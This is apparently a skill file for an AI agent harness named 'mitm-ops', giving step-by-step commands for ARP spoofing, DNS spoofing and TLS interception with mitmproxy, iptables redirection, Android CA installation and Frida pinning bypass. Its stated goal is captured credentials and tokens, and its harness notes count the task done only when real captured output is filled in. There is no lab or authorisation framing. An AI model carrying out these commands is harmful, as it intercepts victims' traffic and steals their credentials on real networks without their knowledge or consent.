---
name: mitm-ops
description: ARP spoof, DNS spoof, TLS intercept with mitmproxy
---

# Man in the middle

## ARP spoof (same LAN)

- `sysctl -w net.ipv4.ip_forward=1`
- `arpspoof -i eth0 -t <victim> <gateway>` and the reverse in a second
  shell, or one command: `bettercap -iface eth0 -eval
  "set arp.spoof.targets <victim>; arp.spoof on; net.sniff on"`.

## TLS interception

1. Run mitmproxy on the box: `mitmproxy --mode transparent --showhost
   -p 8080` (or `--mode regular`).
2. Redirect traffic: `iptables -t nat -A PREROUTING -i eth0 -p tcp
   --dport 443 -j REDIRECT --to-port 8080` (and 80 -> 8080).
3. Trust: the client must accept the mitmproxy CA. For browsers import it;
   for Android push to `/system/etc/security/cacerts/` or use a Magisk
   module; for pinned apps bypass pinning with Frida first.
4. Read the flows: `mitmproxy` UI, or `mitmdump -w flows.mitm` and replay
   with `mitmproxy.io`.

## DNS spoofing

- `bettercap`: `set dns.spoof.domains target.com; dns.spoof on`.
- Or run your own resolver and answer with the attacker IP via
  `dnsmasq --address=/target.com/<ip>`.

## Output

Captured credentials, tokens, or the proof a request was replayed.

## Harness

- Load with `skill_view`; the prompt lists only name and description.
- Data from the network taints the session (fetch, web_search, web_extract,
  browser): exec calls ask for approval afterwards, even in auto.
- Done means the Output section above is filled from real command output, not
  summarised.
